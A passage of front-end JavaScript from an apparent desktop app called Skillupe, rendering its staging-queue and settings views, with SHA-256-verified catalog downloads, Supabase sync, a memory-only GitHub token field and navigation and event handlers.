              '<button type="button" class="btn icon-only-btn js-tip-target" id="btnQRemove" aria-label="' + escHtml(t.qRemoveBtn) + '" data-tip="' + escHtml(t.qRemoveBtn) + '">' + actIco("act-exclude", 16) + '</button>' +
            '</div>' +
          '</div>';
          document.getElementById("btnQBack").onclick = function () {
            const prevId = state.qLastTriggerId;
            state.queueDetailId = null;
            state.queueMsg = "";
            renderAll();
            const cardBtn = prevId ? findCardByDataId(".js-open-q", prevId) : null;
            focusFirstAvailable([cardBtn, "#btnQBatchOpen", '.side-btn[data-view="queue"]']);
          };
          document.getElementById("btnQInstOne").onclick = async function () {
            if (hasTauri()) {
              const res = await window.__TAURI__.core.invoke("queue_install_sandbox", { itemIds: [it.id], confirmed: true });
              state.queue = res.queue; state.queueMsg = res.message;
            } else {
              it.installed_in_sandbox = true; state.queueMsg = pt() ? "Instalado no sandbox [Simulado]." : "Installed in sandbox [Simulated].";
            }
            renderAll();
            focusFirstAvailable(["#btnQInstOne", "#btnQBack"]);
          };
          const rb = document.getElementById("btnQRollback");
          if (rb) rb.onclick = async function () {
            if (hasTauri()) {
              const res = await window.__TAURI__.core.invoke("queue_rollback_replaced", { itemId: it.id });
              state.queue = res.queue; state.queueMsg = res.message;
            }
            renderAll();
            focusFirstAvailable(["#btnQRollback", "#btnQBack"]);
          };
          const sb = document.getElementById("btnQSendBuilder");
          if (sb) sb.onclick = function () {
            if (!state.builderSkills.some(function (s) { return s.name === it.name; })) {
              state.builderSkills.push({ id: it.id, cat: "fe2", domain_category: it.domain_category || "uncategorized", compat_badges: itemCompatBadges(it), icon: "shield", name: it.name, creator: it.creator, isLocal: false, desc: pt() ? it.relation_reason_pt : it.relation_reason_en, requiredMcp: null, selected: true, pinned: false, excluded: false });
            }
            navigateToView("builder", { focusSelector: "#btnToggleManifest" });
          };
          document.getElementById("btnQRemove").onclick = async function () {
            if (hasTauri()) state.queue = await window.__TAURI__.core.invoke("queue_remove_item", { itemId: it.id });
            else state.queue.items = state.queue.items.filter(function (x) { return x.id !== it.id; });
            state.queueDetailId = null;
            renderAll();
            focusFirstAvailable([".js-open-q", "#btnQBatchOpen", '.side-btn[data-view="queue"]']);
          };
          if (state.focusDetailBackOnce) {
            state.focusDetailBackOnce = false;
            document.getElementById("btnQBack").focus();
          }
          return;
        }
      }

      root.innerHTML = '<div class="space-between">' +
          '<h1 class="page-h1">' + escHtml(t.navQueue) + ' (' + qItems.length + ')</h1>' +
          (qItems.length ? '<button type="button" class="btn-primary" id="btnQBatchOpen">' + actIco("act-install", 16) + '<span>' + escHtml(t.qBatchBtn.replace("{n}", String(qItems.length))) + '</span></button>' : '') +
        '</div>' +
        (state.queueBatchConfirmOpen ? '<div class="detail-box"><strong>' + escHtml(t.qConfirmTitle) + '</strong><span class="muted-note">' + escHtml(t.qConfirmNote) + '</span><div class="row-wrap"><button type="button" class="btn-primary" id="btnQBatchConfirm">' + actIco("act-install", 16) + '<span>' + escHtml(t.qConfirmBtn) + '</span></button><button type="button" class="btn" id="btnQBatchCancel">' + escHtml(t.qCancelBtn) + '</button></div></div>' : '') +
        (state.queueMsg ? '<div class="detail-box"><span class="tag-ok">' + escHtml(state.queueMsg) + '</span></div>' : '') +
        (qItems.length === 0 ? '<div class="detail-panel empty-state-box"><img src="assets/branding/skillupe-penguin-09.png" alt="" aria-hidden="true" width="64" height="64" class="mascot-inline" /><p class="muted-note" style="margin:0;">' + escHtml(t.qEmpty) + '</p></div>'
          : '<div class="card-grid">' + qItems.map(function (it) {
              const rel = relationBadge(it);
              const dom = it.domain_category || "uncategorized";
              const isRisk = Boolean(it.quarantine_required || (it.risk_flags && it.risk_flags.length));
              return '<article class="catalog-card' + (isRisk ? ' is-risk' : '') + '">' +
                '<button type="button" class="card-main-btn js-open-q" data-id="' + escHtml(it.id) + '">' +
                  '<div class="space-between" style="width:100%;"><div class="row-wrap"><img src="' + escHtml(itemPrimaryIconSrc(it)) + '" alt="" aria-hidden="true" width="24" height="24" class="node-badge-ico" /><strong class="mono">' + escHtml(it.name) + '</strong></div><span class="' + rel.cls + '">' + escHtml(rel.lbl) + '</span></div>' +
                  '<span class="muted-note mono">' + escHtml(it.repo || it.creator || "") + '</span>' +
                  '<span class="muted-note">' + escHtml((pt() ? it.relation_reason_pt : it.relation_reason_en) || (pt() ? "Item adicionado à fila para revisão segura." : "Item queued for safe review.")) + '</span>' +
                  (it.installed_in_sandbox ? '<span class="tag-ok" style="align-self:flex-start;">Sandbox OK</span>' : '') +
                '</button>' +
                '<div class="card-badge-footer">' +
                  compatBadgesSquareHtml(itemCompatBadges(it)) +
                  typeBadgeSquareHtml(it) +
                  catBadgeSquareHtml(dom) +
                  (isRisk ? quarantineBadgeSquareHtml() : '') +
                '</div>' +
              '</article>';
            }).join("") + '</div>');
      const bOpen = document.getElementById("btnQBatchOpen");
      if (bOpen) bOpen.onclick = function () {
        state.queueBatchConfirmOpen = true;
        renderOtherView();
        focusFirstAvailable(["#btnQBatchConfirm", "#btnQBatchCancel"]);
      };
      const bCan = document.getElementById("btnQBatchCancel");
      if (bCan) bCan.onclick = function () {
        state.queueBatchConfirmOpen = false;
        renderOtherView();
        focusFirstAvailable(["#btnQBatchOpen", ".js-open-q"]);
      };
      const bConf = document.getElementById("btnQBatchConfirm");
      if (bConf) bConf.onclick = async function () {
        const ids = qItems.map(function (x) { return x.id; });
        if (hasTauri()) {
          const res = await window.__TAURI__.core.invoke("queue_install_sandbox", { itemIds: ids, confirmed: true });
          state.queue = res.queue; state.queueMsg = res.message;
        } else {
          qItems.forEach(function (x) { x.installed_in_sandbox = true; });
          state.queueMsg = pt() ? "Lote instalado no sandbox [Simulado]." : "Batch installed in sandbox [Simulated].";
        }
        state.queueBatchConfirmOpen = false;
        renderAll();
        focusFirstAvailable(["#btnQBatchOpen", ".js-open-q", '.side-btn[data-view="queue"]']);
      };
      document.querySelectorAll(".js-open-q").forEach(function (b) {
        b.onclick = function () {
          state.qLastTriggerId = b.getAttribute("data-id");
          state.queueDetailId = state.qLastTriggerId;
          state.queueMsg = "";
          state.focusDetailBackOnce = true;
          renderOtherView();
        };
      });
      return;
    }

    const titles = { settings: t.navSettings };
    const sbCfg = state.supabaseConfig || { supabase_url: "https://adztlzsubzxreetgfmql.supabase.co", publishable_key: "sb_publishable_...", auto_sync_on_start: true, sync_interval_minutes: 360, last_synced_at_utc: null };
    const sbLast = sbCfg.last_synced_at_utc || (pt() ? "Ainda não sincronizado (usando snapshot embutido)" : "Not synced yet (using bundled snapshot)");
    const fc = state.fullCatalogStatus || { installed: false, checksum_verified: false, total_items: 0, compressed_bytes: 0, cache_dir: "~/.cache/skillupe/full-catalog", message: "" };
    const fcMb = fc.compressed_bytes ? (fc.compressed_bytes / 1048576).toFixed(2) + " MB" : "33.08 MB";
    root.innerHTML = '<div class="detail-panel">' +
      '<div class="row-wrap"><img src="assets/branding/skillupe-penguin-10.png" alt="" aria-hidden="true" width="44" height="44" class="mascot-inline" /><div><h1 class="page-h1">' + escHtml(titles[state.view] || state.view) + '</h1><span class="muted-note">Skillupe · Find, update and pack agent skills. (AGPL-3.0-or-later)</span></div></div>' +
      '<div class="card-grid">' +
        '<div class="detail-box"><strong>' + escHtml(pt() ? "Catálogo Completo da Release (155.960 itens)" : "Full Release Catalog (155,960 items)") + '</strong>' +
          '<span class="muted-note" style="font-size:12px;">' + escHtml(fc.installed
            ? (pt() ? "Instalado e verificado por SHA-256 (" + fmtNum(fc.total_items) + " itens · " + fcMb + "). Busca paginada no motor Rust sem carregar 564 MB na UI." : "Installed and SHA-256 verified (" + fmtNum(fc.total_items) + " items · " + fcMb + "). Paginated in Rust without loading 564 MB into the UI.")
            : (pt() ? "Opcional (33 MB gzip). Baixa da release oficial com validação SHA-256 e cache atômico; fallback automático para os 12.000 itens embutidos se ausente ou offline." : "Optional (33 MB gzip). Downloads from official release with SHA-256 check and atomic cache; automatic fallback to the 12,000 bundled items if missing or offline.")) + '</span>' +
          '<span class="mono muted-note" style="font-size:11.5px;overflow-wrap:anywhere;">' + escHtml(fc.cache_dir || "") + '</span>' +
          (state.fullCatalogMsg ? '<span class="' + (state.fullCatalogOk ? 'tag-ok' : 'tag-quar') + '" style="align-self:flex-start;">' + escHtml(state.fullCatalogMsg) + '</span>' : '') +
          '<div class="row-wrap">' +
            '<button type="button" class="btn-primary" id="btnDownloadFullCatalog"' + (state.fullCatalogDownloading ? ' disabled' : '') + '>' + actIco("act-install", 16) + '<span>' + escHtml(state.fullCatalogDownloading ? (pt() ? "Baixando e validando SHA-256..." : "Downloading & verifying SHA-256...") : (fc.installed ? (pt() ? "Rebaixar catálogo completo" : "Re-download full catalog") : (pt() ? "Baixar catálogo completo (33 MB)" : "Download full catalog (33 MB)"))) + '</span></button>' +
            (fc.installed ? '<button type="button" class="btn" id="btnToggleUseFull">' + actIco("act-view-grid", 16) + '<span>' + escHtml(state.useFullCatalog ? (pt() ? "Usando completo (voltar a 12k)" : "Using full (switch to 12k)") : (pt() ? "Ativar busca no completo" : "Enable full catalog search")) + '</span></button>' : '') +
            (fc.installed ? '<button type="button" class="btn" id="btnRemoveFullCatalog">' + actIco("act-exclude", 16) + '<span>' + escHtml(pt() ? "Remover cache completo" : "Remove full cache") + '</span></button>' : '') +
          '</div>' +
          '<details class="roots-details" style="margin-top:6px;"><summary style="min-height:28px;">' + escHtml(pt() ? "Importar pasta local (offline com SHA256SUMS)" : "Import local folder (offline with SHA256SUMS)") + '</summary>' +
            '<div class="row-wrap" style="margin-top:6px;">' +
              '<label for="inputFullLocalDir" class="sr-only">' + escHtml(pt() ? "Pasta com catalog-full.jsonl.gz, manifest-full.json e SHA256SUMS" : "Folder with catalog-full.jsonl.gz, manifest-full.json and SHA256SUMS") + '</label>' +
              '<input type="text" id="inputFullLocalDir" class="text-field mono" style="flex:1;min-width:180px;" placeholder="' + escHtml(pt() ? "/caminho/para/pasta-com-catalog-full" : "/path/to/folder-with-catalog-full") + '" value="' + escHtml(state.fullCatalogLocalDir || "") + '" />' +
              '<button type="button" class="btn" id="btnImportFullLocal"' + (state.fullCatalogDownloading ? ' disabled' : '') + '>' + escHtml(pt() ? "Validar e importar" : "Verify & import") + '</button>' +
            '</div>' +
          '</details>' +
        '</div>' +
        '<div class="detail-box"><strong>' + escHtml(pt() ? "Catálogo Supabase (leitura pública)" : "Supabase Catalog (public read-only)") + '</strong>' +
          '<span class="muted-note mono" style="font-size:12px;overflow-wrap:anywhere;">' + escHtml(sbCfg.supabase_url || "") + '</span>' +
          '<span class="muted-note" style="font-size:12px;">' + escHtml((pt() ? "Última sincronização (UTC): " : "Last sync (UTC): ") + sbLast) + '</span>' +
          (state.supabaseSyncMsg ? '<span class="' + (state.supabaseSyncOk ? 'tag-ok' : 'tag-wait') + '" style="align-self:flex-start;">' + escHtml(state.supabaseSyncMsg) + '</span>' : '') +
          '<div class="row-wrap"><button type="button" class="btn-primary" id="btnSyncSupabaseNow"' + (state.supabaseSyncing ? ' disabled' : '') + '>' + actIco("act-update", 16) + '<span>' + escHtml(state.supabaseSyncing ? (pt() ? "Sincronizando..." : "Syncing...") : (pt() ? "Sincronizar catálogo agora" : "Sync catalog now")) + '</span></button></div>' +
        '</div>' +
        '<div class="detail-box"><strong>' + escHtml(pt() ? "Atalhos globais (UX-D3)" : "Global shortcuts (UX-D3)") + '</strong><span>' + escHtml(t.settingsShortcuts) + '</span></div>' +
        '<div class="detail-box"><strong>' + escHtml(pt() ? "Token GitHub pessoal (opcional)" : "Personal GitHub token (optional)") + '</strong>' +
          '<label for="inputGhToken" class="muted-note" style="font-size:12px;">' + escHtml(pt() ? "Nunca obrigatorio. Mantido apenas em memoria nesta sessao; jamais gravado em pacote, manifesto, snapshot ou logs." : "Never required. Kept in memory for this session only; never written to packages, manifests, snapshots, or logs.") + '</label>' +
          '<input type="password" id="inputGhToken" class="text-field mono" placeholder="github_pat_..." value="' + escHtml(state.githubTokenMemoryOnly) + '" />' +
        '</div>' +
      '</div>' +
      '<div><button type="button" class="btn-primary" id="btnBackBuilder">' + escHtml(t.backBuilder) + '</button></div>' +
    '</div>';
    const bDlFull = document.getElementById("btnDownloadFullCatalog");
    if (bDlFull) bDlFull.onclick = function () { downloadFullCatalogRelease(); };
    const bTogFull = document.getElementById("btnToggleUseFull");
    if (bTogFull) bTogFull.onclick = function () { state.useFullCatalog = !state.useFullCatalog; state.catalogPage = 1; state.fullCatalogQueryKey = ""; renderAll(); };
    const bRemFull = document.getElementById("btnRemoveFullCatalog");
    if (bRemFull) bRemFull.onclick = function () { removeFullCatalogCache(); };
    const inLocalFull = document.getElementById("inputFullLocalDir");
    if (inLocalFull) inLocalFull.oninput = function () { state.fullCatalogLocalDir = this.value; };
    const bImpFull = document.getElementById("btnImportFullLocal");
    if (bImpFull) bImpFull.onclick = function () { importFullCatalogLocal(); };
    const bSync = document.getElementById("btnSyncSupabaseNow");
    if (bSync) bSync.onclick = function () { runSupabaseSync(); };
    const tok = document.getElementById("inputGhToken");
    if (tok) tok.oninput = function () { state.githubTokenMemoryOnly = this.value; };
    document.getElementById("btnBackBuilder").onclick = function () { navigateToView("builder", { focusSelector: '.side-btn[data-view="builder"]' }); };
  }

  function findCardByDataId(selector, idVal) {
    const list = document.querySelectorAll(selector);
    for (let i = 0; i < list.length; i++) {
      if (list[i].getAttribute("data-id") === idVal) return list[i];
    }
    return null;
  }

  function focusFirstAvailable(candidates) {
    for (let i = 0; i < candidates.length; i++) {
      const c = candidates[i];
      if (!c) continue;
      const el = typeof c === "string" ? document.querySelector(c) : c;
      if (el && !el.disabled && !el.hidden) {
        el.focus();
        return true;
      }
    }
    return false;
  }

  function resetTransientViewStates() {
    state.invDetailIdx = null;
    state.sandboxDetailId = null;
    state.catalogDetailId = null;
    state.fullCatalogDetailItem = null;
    state.queueDetailId = null;
    state.queueBatchConfirmOpen = false;
    state.focusDetailBackOnce = false;
    hideBadgeTooltip();
    closePopover();
    const sb = document.getElementById("sidebar");
    if (sb) sb.classList.remove("is-open");
    const bm = document.getElementById("btnMenuToggle");
    if (bm) bm.setAttribute("aria-expanded", "false");
  }

  function navigateToView(targetView, opts) {
    const options = opts || {};
    resetTransientViewStates();
    state.view = targetView;
    if (options.resetCatalogPage) state.catalogPage = 1;
    if (options.invSubTab) state.invSubTab = options.invSubTab;
    renderAll();
    if (options.focusSelector) {
      focusFirstAvailable([options.focusSelector]);
    }
  }

  function renderAll(focusKey) {
    const t = d();
    document.documentElement.lang = state.lang;
    document.title = t.pageTitle;
    document.querySelectorAll("[data-i18n-aria]").forEach(function (el) {
      const k = el.getAttribute("data-i18n-aria");
      if (t[k]) el.setAttribute("aria-label", t[k]);
    });

    document.getElementById("grpExplore").textContent = t.grpExplore;
    document.getElementById("grpManage").textContent = t.grpManage;
    document.getElementById("navHome").textContent = t.navHome;
    document.getElementById("navSkills").textContent = t.navSkills;
    document.getElementById("navPlugins").textContent = t.navPlugins;
    document.getElementById("navMods").textContent = t.navMods;
    document.getElementById("navConnectors").textContent = t.navConnectors;
    document.getElementById("navBuilder").textContent = t.navBuilder;
    document.getElementById("navQueue").textContent = t.navQueue;
    document.getElementById("navInventory").textContent = t.navInventory;
    document.getElementById("navSettings").textContent = t.navSettings;
    document.getElementById("cntInv").textContent = String(state.inventory.total_entries);
    document.getElementById("cntQueue").textContent = String((state.queue.items || []).length);
    const bMenu = document.getElementById("btnMenuToggle");
    if (bMenu) { bMenu.setAttribute("aria-label", t.lblMenu); bMenu.setAttribute("data-tip", t.lblMenu); }

    const bCol = document.getElementById("btnCollapseSidebar");
    const colLbl = state.sidebarCollapsed ? t.expandSide : t.collapseSide;
    bCol.setAttribute("aria-label", colLbl);
    bCol.setAttribute("data-tip", colLbl);
    bCol.setAttribute("aria-pressed", state.sidebarCollapsed ? "true" : "false");
    const icoCol = document.getElementById("icoCollapseSidebar");
    if (icoCol) icoCol.src = state.sidebarCollapsed ? "assets/badges/act-sidebar-expand.png" : "assets/badges/act-sidebar-collapse.png";
    document.getElementById("appLayout").classList.toggle("sidebar-collapsed", state.sidebarCollapsed);

    document.getElementById("lblSearch").textContent = t.lblSearch;
    document.getElementById("globalSearch").placeholder = t.searchPh;
    document.getElementById("lblCliSelect").textContent = t.lblCliSelect;
    const isExploreView = ["home", "skills", "plugins", "mods", "connectors"].indexOf(state.view) !== -1;
    const optAll = document.getElementById("optCliAll");
    if (optAll) {
      optAll.textContent = pt() ? "Todos os CLIs" : "All CLIs";
      optAll.hidden = !isExploreView;
      optAll.disabled = !isExploreView;
    }
    if (!isExploreView && state.cli === "all") {
      state.cli = state.lastConcreteCli || "claude";
    }
    document.getElementById("cliSelect").value = state.cli;

    const pill = document.getElementById("btnHealthPill");
    const pillTxt = document.getElementById("healthPillText") || pill;
    const ov = state.updater;
    pill.classList.remove("is-quar", "is-wait");
    if (ov && ov.network_mode !== "online") {
      pill.classList.add("is-wait");
      pillTxt.textContent = t.healthOfflineTpl
        .replace("{mode}", ov.network_mode === "offline" ? "Offline" : "Rate limit")
        .replace("{ts}", fmtEpoch(ov.last_checked_epoch));
    } else if (ov && ov.quarantine_count > 0) {
      pill.classList.add("is-quar");
      pillTxt.textContent = t.healthQuarTpl
        .replace("{q}", String(ov.quarantine_count))
        .replace("{ok}", String(ov.auto_ok_count));
    } else if (ov) {
      pillTxt.textContent = t.healthUpdTpl
        .replace("{ok}", String(ov.auto_ok_count))
        .replace("{av}", String(ov.update_available_count));
    } else {
      const healthTpl = state.inventory.is_simulated ? t.healthSimTpl : t.healthRealTpl;
      pillTxt.textContent = healthTpl
        .replace("{n}", String(state.inventory.total_entries))
        .replace("{t}", String(state.inventory.tracked_count));
    }
    const langBtn = document.getElementById("btnLangToggle");
    const langTxt = document.getElementById("langBtnText");
    if (langTxt) langTxt.textContent = t.langBtn;
    if (langBtn) {
      const lTip = pt() ? "Idioma atual: PT (trocar para EN)" : "Current language: EN (switch to PT)";
      langBtn.setAttribute("aria-label", lTip);
      langBtn.setAttribute("data-tip", lTip);
    }
    document.getElementById("badgeAppVer").textContent = "v" + state.runtime.app_version;
    const repoLink = document.getElementById("linkGithubRepo");
    const profLink = document.getElementById("linkGithubProfile");
    if (repoLink) {
      const rt = pt() ? "Repositório do Skillupe no GitHub" : "Skillupe repository on GitHub";
      repoLink.setAttribute("aria-label", rt);
      repoLink.setAttribute("data-tip", rt);
    }
    if (profLink) {
      const ptLbl = pt() ? "Perfil de André no GitHub" : "André's profile on GitHub";
      profLink.setAttribute("aria-label", ptLbl);
      profLink.setAttribute("data-tip", ptLbl);
    }

    document.querySelectorAll(".side-btn").forEach(function (b) {
      if (b.getAttribute("data-view") === state.view) b.setAttribute("aria-current", "page");
      else b.removeAttribute("aria-current");
    });

    const isBuilder = state.view === "builder";
    document.getElementById("builderRoot").hidden = !isBuilder;
    document.getElementById("otherViewRoot").hidden = isBuilder;
    if (isBuilder) renderBuilder();
    else renderOtherView();

    if (focusKey) {
      const scope = state.builderMode === "diagram" ? "#diagramView " : "#standardView ";
      const el = document.querySelector(scope + '[data-focus-key="' + focusKey + '"]');
      if (el) { suppressFocusOpen = true; el.focus(); suppressFocusOpen = false; }
    }
  }

  async function runUpdaterCmd(cmd, args) {
    if (hasTauri()) {
      const res = await window.__TAURI__.core.invoke(cmd, args);
      state.updater = res.overview;
      state.updaterMsg = res.message;
    } else {
      state.updaterMsg = pt() ? "Acao executada no modo previa [Simulado]." : "Action ran in preview mode [Simulated].";
    }
    renderAll();
  }

  async function queryRustCatalogPage() {
    if (!hasTauri()) return;
    const isFull = Boolean(state.useFullCatalog && state.fullCatalogStatus && state.fullCatalogStatus.installed);
    const cmd = isFull ? "query_full_catalog" : "query_bundled_catalog";
    state.fullCatalogLoading = true;
    try {
      const res = await window.__TAURI__.core.invoke(cmd, {
        query: {
          tab: state.view,
          query: state.query.trim(),
          category: state.fCategory,
          subcategory: state.fSubcategory,
          tag: state.fTag.trim(),
          cli: state.cli,
          risk: state.fRisk,
          confidence: state.fConfidence,
          sort: state.catalogSort,
          page: state.catalogPage,
          page_size: 48
        }
      });
      if (res && res.ok) {
        state.fullCatalogPageData = res;
        state.fullCatalogOk = true;
      } else if (isFull) {
        state.useFullCatalog = false;
        state.fullCatalogOk = false;
        state.fullCatalogQueryKey = "";
        state.fullCatalogMsg = (res && res.message) || (pt() ? "Fallback automático para catálogo embutido." : "Automatic fallback to bundled catalog.");
      } else {
        state.fullCatalogPageData = res;
        state.fullCatalogOk = false;
        state.fullCatalogMsg = (res && res.message) || (pt() ? "Erro ao consultar índice embutido." : "Error querying bundled index.");
      }
    } catch (e) {
      if (isFull) {
        state.useFullCatalog = false;
        state.fullCatalogQueryKey = "";
      }
      state.fullCatalogOk = false;
      state.fullCatalogMsg = String(e);
    } finally {
      state.fullCatalogLoading = false;
    }
    renderOtherView();
  }

  async function importFullCatalogLocal() {
    if (!hasTauri() || state.fullCatalogDownloading) return;
    const dir = (state.fullCatalogLocalDir || "").trim();
    if (!dir) {
      state.fullCatalogOk = false;
      state.fullCatalogMsg = pt() ? "Informe o caminho da pasta contendo catalog-full.jsonl.gz, manifest-full.json e SHA256SUMS." : "Enter the folder path containing catalog-full.jsonl.gz, manifest-full.json and SHA256SUMS.";
      renderAll();
      return;
    }
    state.fullCatalogDownloading = true;
    state.fullCatalogOk = true;
    state.fullCatalogMsg = pt() ? "Validando SHA-256 e importando catálogo local..." : "Verifying SHA-256 and importing local catalog...";
    renderAll();
    try {
      const st = await window.__TAURI__.core.invoke("import_full_catalog_local", { sourceDir: dir });
      state.fullCatalogStatus = st;
      state.useFullCatalog = Boolean(st && st.installed);
      state.fullCatalogQueryKey = "";
      state.fullCatalogOk = true;
      state.fullCatalogMsg = st.message || (pt() ? "Catálogo local importado com SHA-256 válido." : "Local catalog imported with valid SHA-256.");
    } catch (e) {
      state.fullCatalogOk = false;
      state.fullCatalogMsg = (pt() ? "Erro recuperável na importação (embutido preservado): " : "Recoverable import error (bundled preserved): ") + String(e);
    } finally {
      state.fullCatalogDownloading = false;
      renderAll();
    }
  }

  async function downloadFullCatalogRelease() {
    if (!hasTauri() || state.fullCatalogDownloading) return;
    state.fullCatalogDownloading = true;
    state.fullCatalogOk = true;
    state.fullCatalogMsg = pt() ? "Baixando catalog-full.jsonl.gz (33 MB) e validando SHA-256..." : "Downloading catalog-full.jsonl.gz (33 MB) and verifying SHA-256...";
    renderAll();
    try {
      const st = await window.__TAURI__.core.invoke("download_full_catalog_release", { releaseUrl: null });
      state.fullCatalogStatus = st;
      state.useFullCatalog = Boolean(st && st.installed);
      state.fullCatalogQueryKey = "";
      state.fullCatalogOk = true;
      state.fullCatalogMsg = st.message || (pt() ? "Catálogo completo verificado e pronto." : "Full catalog verified and ready.");
    } catch (e) {
      state.fullCatalogOk = false;
      state.fullCatalogMsg = (pt() ? "Erro recuperável (embutido preservado): " : "Recoverable error (bundled preserved): ") + String(e);
    } finally {
      state.fullCatalogDownloading = false;
      renderAll();
    }
  }

  async function removeFullCatalogCache() {
    if (!hasTauri()) return;
    state.fullCatalogStatus = await window.__TAURI__.core.invoke("remove_full_catalog_cache");
    state.useFullCatalog = false;
    state.fullCatalogPageData = null;
    state.fullCatalogQueryKey = "";
    state.fullCatalogOk = true;
    state.fullCatalogMsg = pt() ? "Cache do catálogo completo removido; operando com os 12.000 itens embutidos." : "Full catalog cache removed; using the 12,000 bundled items.";
    renderAll();
  }

  async function runSupabaseSync() {
    if (!hasTauri() || state.supabaseSyncing) return;
    state.supabaseSyncing = true;
    renderAll();
    try {
      const res = await window.__TAURI__.core.invoke("trigger_supabase_sync");
      state.supabaseSyncOk = Boolean(res && res.ok);
      state.supabaseSyncMsg = (res && res.message) || "";
      state.supabaseConfig = await window.__TAURI__.core.invoke("get_supabase_sync_config");
      if (res && res.ok) {
        state.snapshotMeta = await window.__TAURI__.core.invoke("get_catalog_snapshot_meta");
        state.fullCatalogQueryKey = "";
        state.fullCatalogPageData = null;
      }
    } catch (e) {
      state.supabaseSyncOk = false;
      state.supabaseSyncMsg = String(e);
    } finally {
      state.supabaseSyncing = false;
      renderAll();
    }
  }

  async function loadFromTauri() {
    if (hasTauri()) {
      try {
        const [inv, rt, upd, q] = await Promise.all([
          window.__TAURI__.core.invoke("scan_local_inventory"),
          window.__TAURI__.core.invoke("get_runtime_info"),
          window.__TAURI__.core.invoke("get_updater_overview"),
          window.__TAURI__.core.invoke("get_staging_queue")
        ]);
        try {
          state.snapshotMeta = await window.__TAURI__.core.invoke("get_catalog_snapshot_meta");
        } catch (_) {
          state.snapshotMeta = null;
        }
        try {
          state.supabaseConfig = await window.__TAURI__.core.invoke("get_supabase_sync_config");
        } catch (_) {
          state.supabaseConfig = null;
        }
        try {
          state.fullCatalogStatus = await window.__TAURI__.core.invoke("get_full_catalog_status");
          state.useFullCatalog = Boolean(state.fullCatalogStatus && state.fullCatalogStatus.installed && state.fullCatalogStatus.checksum_verified);
        } catch (_) {
          state.fullCatalogStatus = null;
        }
        inv.is_simulated = false;
        state.inventory = inv;
        state.runtime = rt;
        state.updater = upd;
        state.catalog = [];
        state.queue = q;
        state.builderSkills = buildStageSkillsFromInventory(inv);
        renderAll();
        if (state.supabaseConfig && state.supabaseConfig.auto_sync_on_start) {
          runSupabaseSync();
        }
        return;
      } catch (err) {
        console.error("Falha ao invocar backend Tauri:", err);
      }
    }
    state.inventory = SIMULATED_INVENTORY;
    state.catalog = fallbackCatalog();
    state.builderSkills = buildStageSkillsFromInventory(SIMULATED_INVENTORY);
    renderAll();
  }

  // Event bindings
  document.querySelectorAll(".side-btn").forEach(function (b) {
    b.onclick = function () {
      navigateToView(b.getAttribute("data-view"), { resetCatalogPage: true });
    };
  });
  document.getElementById("btnMenuToggle").onclick = function () {
    const open = document.getElementById("sidebar").classList.toggle("is-open");
    this.setAttribute("aria-expanded", open ? "true" : "false");
  };
  document.getElementById("btnCollapseSidebar").onclick = function () {
    state.sidebarCollapsed = !state.sidebarCollapsed;
    closePopover();
    renderAll();
  };
  let searchDebounce = null;
  document.getElementById("globalSearch").oninput = function () {
    const val = this.value;
    clearTimeout(searchDebounce);
    searchDebounce = setTimeout(function () {
      state.query = val;
      state.catalogPage = 1;
      renderAll();
    }, 100);
  };
  document.getElementById("cliSelect").onchange = function () {
    state.cli = this.value;
    if (this.value !== "all") state.lastConcreteCli = this.value;
    state.catalogPage = 1;
    state.hookConsentChecked = false;
    invalidateWrite();
    renderAll();
  };
  document.getElementById("btnLangToggle").onclick = function () {
    state.lang = pt() ? "en-US" : "pt-BR";
    renderAll();
    document.getElementById("btnLangToggle").focus();
  };
  document.getElementById("btnHealthPill").onclick = function () {
    navigateToView("inventory", { invSubTab: "sandbox", focusSelector: "#tabInvSb" });
  };
  document.getElementById("btnGoalSiteAll").onclick = function () { state.feOnly = false; state.packName = "pacote-site-completo"; invalidateWrite(); closePopover(); renderAll(); };
  document.getElementById("btnGoalFeOnly").onclick = function () { state.feOnly = true; state.packName = "pacote-front-end"; invalidateWrite(); closePopover(); renderAll(); };
  document.getElementById("btnToggleHookDrawer").onclick = function () { state.hookDrawerOpen = !state.hookDrawerOpen; renderManifestAndHook(); };
  document.getElementById("chkHookConsent").onchange = function () { state.hookConsentChecked = this.checked; renderManifestAndHook(); };
  document.getElementById("btnHookInstall").onclick = async function () {
    if (!state.hookConsentChecked) return;
    if (hasTauri()) {
      const res = await window.__TAURI__.core.invoke("install_cli_hook", { cli: state.cli, consentConfirmed: true });
      state.hookStatus = res.status;
    } else {
      state.hookStatus.installed = true;
    }
    state.hookConsentChecked = false;
    invalidateWrite();
    refreshPreviewAndHook();
  };
  document.getElementById("btnHookRemove").onclick = async function () {
    if (hasTauri()) {
      const res = await window.__TAURI__.core.invoke("remove_cli_hook", { cli: state.cli });
      state.hookStatus = res.status;
    } else {
      state.hookStatus.installed = false;
    }
    invalidateWrite();
    refreshPreviewAndHook();
  };
  document.getElementById("btnHookCleanup").onclick = async function () {
    if (hasTauri()) {
      await window.__TAURI__.core.invoke("cleanup_cli_orphan_sessions");
    }
    refreshPreviewAndHook();
  };
  document.getElementById("btnViewStd").onclick = function () { state.builderMode = "standard"; closePopover(); renderAll(); };
  document.getElementById("btnViewDiag").onclick = function () { state.builderMode = "diagram"; closePopover(); renderAll(); };
  document.getElementById("btnToggleManifest").onclick = function () { state.manifestOpen = !state.manifestOpen; closePopover(); renderManifestAndHook(); };
  document.getElementById("btnCloseManifest").onclick = function () { state.manifestOpen = false; renderManifestAndHook(); document.getElementById("btnToggleManifest").focus(); };
  document.getElementById("inputPackName").oninput = function () { state.packName = this.value; invalidateWrite(); refreshPreviewAndHook(); };
  document.getElementById("radioGlobal").onchange = function () { if (this.checked) { state.scope = "global"; invalidateWrite(); refreshPreviewAndHook(); } };
  document.getElementById("radioWorkspace").onchange = function () { if (this.checked) { state.scope = "workspace"; invalidateWrite(); refreshPreviewAndHook(); } };
  document.getElementById("inputWorkspaceRoot").oninput = function () { state.workspaceRoot = this.value; invalidateWrite(); refreshPreviewAndHook(); };
  document.getElementById("chkPrereqAck").onchange = function () { state.prereqAckMap[mcpKey()] = this.checked; invalidateWrite(); renderManifestAndHook(); };
  document.getElementById("chkCodexLegacy").onchange = function () { state.codexLegacySlash = this.checked; invalidateWrite(); refreshPreviewAndHook(); };
  document.getElementById("btnGenerateMd").onclick = async function () {
    if (this.disabled) return;
    const req = buildPackageRequest();
    if (hasTauri()) {
      state.writeResult = await window.__TAURI__.core.invoke("write_skill_package", { request: req });
    } else {
      const prev = computeBrowserPreview(req);
      const pend = prev.missing_required_mcp || req.cli === "generic" || !req.hook_active;
      state.writeResult = {
        ok: true,
        status: pend ? "generated_pending" : "ready",
        target_path: prev.target_path,
        backup_path: null,
